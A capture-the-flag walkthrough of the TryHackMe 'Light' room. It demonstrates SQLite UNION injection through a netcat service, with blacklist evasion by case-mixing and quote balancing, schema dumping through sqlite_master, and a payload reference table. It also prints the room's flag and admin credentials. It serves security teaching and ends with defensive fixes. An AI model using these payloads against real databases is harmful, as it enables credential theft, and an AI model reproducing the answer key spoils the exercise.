Written By Aryan Giri

# TryHackMe Light: SQLite Injection Past a Keyword Blacklist

Light is a short TryHackMe challenge that hides a complete SQL injection chain behind one prompt: type a username, get a password. There is no web page, no URL parameter, and no HTTP request, so the whole attack happens inside a netcat session.

| Field | Detail |
| --- | --- |
| Room | https://tryhackme.com/room/lightroom |
| Difficulty | Easy, roughly 60 minutes |
| Structure | One task, one deployable machine, three questions |
| Service | Custom "Light database" app on TCP 1337 |
| Backend | SQLite |
| Skills | Error-based recon, UNION injection, blacklist evasion, schema enumeration |
| Flag | `THM{SQLit3_InJ3cTion_is_SimplE_nO?}` |

## What the room asks for

The room text is short:

> I am working on a database application called Light! Would you like to try it out? If so, the application is running on port 1337. You can connect to it using `nc MACHINE_IP 1337`. You can use the username `smokey` in order to get started.
>
> Note: Please allow the service 2-3 minutes to fully start before connecting to it.

Three questions follow:

1. What is the admin username?
2. What is the password to the username mentioned in question 1?
3. What is the flag?

All three answers come out of the same injection point. No shell, no privilege escalation, no pivoting.

Connect with `rlwrap` so you get line editing and command history instead of fighting a raw socket:

```bash
rlwrap nc 10.48.146.38 1337
```

```text
Welcome to the Light database!
Please enter your username: smokey
Password: vYQ5ngPpw8AdUmL
```

Two things to note before touching anything. The service prints whatever the query returns, and the label `Password:` is hardcoded. Later that same label will print table names and a schema definition. Also, unknown users return `Username not found.`, which gives us a clean oracle for "did my injected branch match anything".

---

## Step 1: Break the query with a single quote

**Payload**

```text
'
```

**Output**

```text
Error: unrecognized token: "''' LIMIT 30"
```

**Why this payload**

A single quote is the cheapest test for string-based SQL injection. If the app uses prepared statements, the quote is stored as data and nothing happens. If the app glues our text into a query string, the quote unbalances the statement and the database complains.

**What the result tells us**

Three separate facts leak from one line:

- `unrecognized token` is SQLite's error wording. The backend is SQLite, not MySQL or PostgreSQL, which decides which catalog tables and functions we can use later.
- The fragment `''' LIMIT 30` is the tail of the real query. Reading it in order: the app's opening quote, our injected quote, the app's closing quote, then `LIMIT 30` appended by the application. SQLite reads two adjacent quotes inside a string as one escaped quote, so it keeps scanning, never finds the end of the string, and reports the leftover text.
- Raw database errors are returned to the client. That is an information disclosure bug on its own, and it is what makes the rest of this attack easy.

We can now model the server-side statement:

```sql
SELECT password FROM usertable WHERE username = '<input>' LIMIT 30
```

The table name `usertable` is confirmed later by the schema dump. What matters now is the shape: one selected column, our input inside single quotes, and a trailing `' LIMIT 30` that we do not control.

---

## Step 2: Probe the filter with a comment

The textbook next move is to comment out the trailing `' LIMIT 30` so it cannot break our syntax.

**Payload**

```text
smokey' uNiOn sElEcT name FROM sqlite_master --
```

**Output**

```text
For strange reasons I can't explain, any input containing /*, -- or, %0b is not allowed :)
```

**Explanation**

The request never reaches SQLite. An input filter rejects it and kindly publishes its own blacklist:

| Blocked | Purpose it defeats |
| --- | --- |
| `--` | Line comment |
| `/*` | Block comment |
| `%0b` | URL-encoded vertical tab, used to smuggle whitespace past naive filters |

Both SQLite comment styles are gone. Notice what is not blocked: a later payload uses `LIKE '%flag%'` successfully, so `%` is fine in general. The filter matches literal substrings. It does not normalise input and it does not understand SQL.

There is a second filter on this room, a keyword blacklist. It is not visible in this session because every payload below already uses mixed case, but it is easy to reproduce:

```text
Please enter your username: UNION
Ahh there is a word in there I don't like :(
Please enter your username: Union
Username not found.
```

So the room defends itself with two blacklists: one for comment markers, one for exact-case keywords. Our injection must survive both and still leave the whole statement syntactically valid, because the app's trailing `' LIMIT 30` is going to stay there no matter what.

---

## Step 3: Bypass with case manipulation and quote balancing

**Payload**

```text
smokey' uNiOn sElEcT name FROM sqlite_master WHERE '1'='1
```

**Query the server actually runs**

```sql
SELECT password FROM usertable WHERE username = 'smokey'
uNiOn sElEcT name FROM sqlite_master WHERE '1'='1' LIMIT 30
```

**Output**

```text
Password: admintable
```

Three techniques are stacked here.

### Case manipulation

SQL keywords are case-insensitive to the parser. `uNiOn sElEcT` executes exactly like `UNION SELECT`. The filter, however, compares strings literally, so it only recognises the uppercase spelling. Mixing case is free and it walks straight past that class of blacklist. This is why the keyword rejection message never appears in our log: the payloads were case-mixed from the start.

### Quote balancing

This is the replacement for a comment. We cannot delete the server's closing quote, so we make it work for us. The payload ends with `'1'='1`, deliberately leaving one string literal open. The application then appends `' LIMIT 30`, and its quote closes our literal:

```sql
WHERE '1'='1' LIMIT 30
```

`'1'='1'` is a string comparison that is always true, so every row of the injected table is returned, and `LIMIT 30` now attaches legally to the compound query instead of causing a syntax error. Nothing was removed. The statement was balanced.

We use `WHERE` because the injected `SELECT` has no condition yet and we need a clause to hang the open literal on. Once a `WHERE` exists, `AND '1'='1` does the same job, which is why later payloads end that way.

A shorter variant also works on this room: end the payload with a lone quote, for example `smokey' UnIon SeLeCt 1 '`. SQLite accepts a string literal as a column alias, so `SELECT 1 ''` is valid and the trailing quote is absorbed as an empty alias.

### UNION column count

`UNION` stacks result sets, and both sides must return the same number of columns. The original query selects one column, so every injected `SELECT` here selects exactly one. Ask for two and SQLite tells you plainly:

```text
Error: SELECTs to the left and right of UNION do not have the same number of result columns
```

Keeping `smokey` at the front also keeps the first branch valid, which matters for reading results in Step 6.

The value `admintable` is a table name printed under the `Password:` label. At this point we are reading arbitrary database content, not credentials.

---

## Step 4: Map the database with sqlite_master

`sqlite_master` is SQLite's built-in schema table. Every SQLite database has one, and it works as the index of the database: one row per table, index, view, and trigger.

| Column | Meaning |
| --- | --- |
| `type` | `table`, `index`, `view`, or `trigger` |
| `name` | Object name |
| `tbl_name` | Table the object belongs to |
| `rootpage` | Internal B-tree page number |
| `sql` | The original `CREATE` statement |

The `sql` column is the prize: it hands us the full column layout without guessing. This is the SQLite equivalent of MySQL's `information_schema` or PostgreSQL's `pg_catalog`.

Step 3 already surfaced `admintable`. Now pull its definition.

**Payload**

```text
smokey' uNiOn sElEcT sql FROM sqlite_master WHERE name='admintable' AND '1'='1
```

**Output**

```text
Password: CREATE TABLE admintable (
                   id INTEGER PRIMARY KEY,
                   username TEXT,
                   password INTEGER)
```

**Explanation**

We swapped `name` for `sql` and filtered to the table we care about. We now know the exact columns to target: `username` and `password`. The full database holds two tables, `usertable` for ordinary accounts such as `smokey`, and `admintable` for the interesting ones.

Two details worth catching:

- Passwords are stored in plaintext, not hashed.
- `password INTEGER` looks wrong for a value like `mamZtAuMlrsEy5bp6q17`. It is not a contradiction. SQLite uses type affinity and dynamic typing, so a column declared `INTEGER` still stores text as text when the value cannot be converted to a number. Declared types are not constraints.

Useful variations: add `WHERE type='table' AND '1'='1` to skip indexes, and use `sqlite_version()` to fingerprint the engine. SQLite has no `version()` function, so `Error: no such function: version` followed by a successful `sqlite_version()` is itself a reliable DBMS check.

---

## Step 5: Enumerate users

**Payload**

```text
smokey' uNiOn sElEcT username FROM admintable WHERE '1'='1
```

**Output**

```text
Password: TryHackMeAdmin
```

That answers question 1. Then a sanity check against the service itself:

```text
Please enter your username: TryHackMeAdmin
Username not found.
```

**Explanation**

The account exists in `admintable`, but the login lookup does not know it. The service authenticates against `usertable`, a different table from the one we are reading. Public walkthroughs of this room report the same credentials failing over SSH as well. Extracted credentials are not automatically valid credentials. Verify before assuming you have a login.

---

## Step 6: Extract the password, then widen the query

**Targeted payload**

```text
smokey' uNiOn sElEcT password FROM admintable WHERE username='TryHackMeAdmin' AND '1'='1
```

```text
Password: mamZtAuMlrsEy5bp6q17
```

That answers question 2, but it is not the flag. Next, check whether a dedicated flag table exists:

```text
smokey' uNiOn sElEcT name FROM sqlite_master WHERE name LIKE '%flag%' AND '1'='1
```

```text
Password: vYQ5ngPpw8AdUmL
```

**How to read this result**

That value is `smokey`'s password from the very first query. The original branch of the `UNION` always returns its row, so when the response is a value you have already seen, your injected branch matched nothing. No table name contains "flag". Recognising this pattern stops you chasing a dead end.

So widen the query instead of narrowing it. Drop the username filter and dump the column:

```text
smokey' uNiOn sElEcT password FROM admintable WHERE '1'='1
```

```text
Password: THM{SQLit3_InJ3cTion_is_SimplE_nO?}
```

**Why this worked**

`admintable` holds two rows: `TryHackMeAdmin` and a row literally named `flag`, whose password field stores the flag string. Filtering on the admin username could only ever return the decoy. The flag was never in a hidden table, it was in the next row of the table we were already reading.

The general lesson: a single response line is a sample of the result set, not a census of it. Confirm the row count and pull everything at once rather than trusting one value.

```text
smokey' uNiOn sElEcT COUNT(*) FROM admintable WHERE '1'='1
smokey' uNiOn sElEcT group_concat(username||':'||password) FROM admintable WHERE '1'='1
```

`group_concat()` collapses every row into one string, which defeats any output truncation and answers all three room questions in a single request. Note that you cannot page with `LIMIT 1 OFFSET 1` here, because the application appends its own `LIMIT 30` and two `LIMIT` clauses is a syntax error.

---

## Payload reference

| Purpose | Injected username |
| --- | --- |
| Error probe | `'` |
| Comment test, blocked | `smokey' uNiOn sElEcT name FROM sqlite_master --` |
| Fingerprint engine | `smokey' uNiOn sElEcT sqlite_version() WHERE '1'='1` |
| List tables | `smokey' uNiOn sElEcT name FROM sqlite_master WHERE type='table' AND '1'='1` |
| Read schema | `smokey' uNiOn sElEcT sql FROM sqlite_master WHERE name='admintable' AND '1'='1` |
| Count rows | `smokey' uNiOn sElEcT COUNT(*) FROM admintable WHERE '1'='1` |
| Dump everything | `smokey' uNiOn sElEcT group_concat(username\|\|':'\|\|password) FROM admintable WHERE '1'='1` |

## Room answers

| Question | Answer |
| --- | --- |
| Admin username | `TryHackMeAdmin` |
| Admin password | `mamZtAuMlrsEy5bp6q17` |
| Flag | `THM{SQLit3_InJ3cTion_is_SimplE_nO?}` |

## What this says about the defence

The room is a clean demonstration of why blacklists fail. It blocked the technique the author expected and nothing else. Comments were banned, but SQL does not need comments to absorb a trailing quote, an always-true comparison does it structurally. Case mixing handled the keyword list, and neither filter ever inspected query grammar.

The real fixes sit upstream of any filter:

- Use parameterised queries so input is bound as data and never parsed as SQL. No quoting or case trick escapes a bound parameter.
- Return generic errors. The whole chain started because a raw SQLite tokenizer error, including `LIMIT 30`, was handed to the client.
- Hash stored credentials and keep secrets out of tables reachable by the same query path.
- Treat input filtering as monitoring, not as a security boundary.

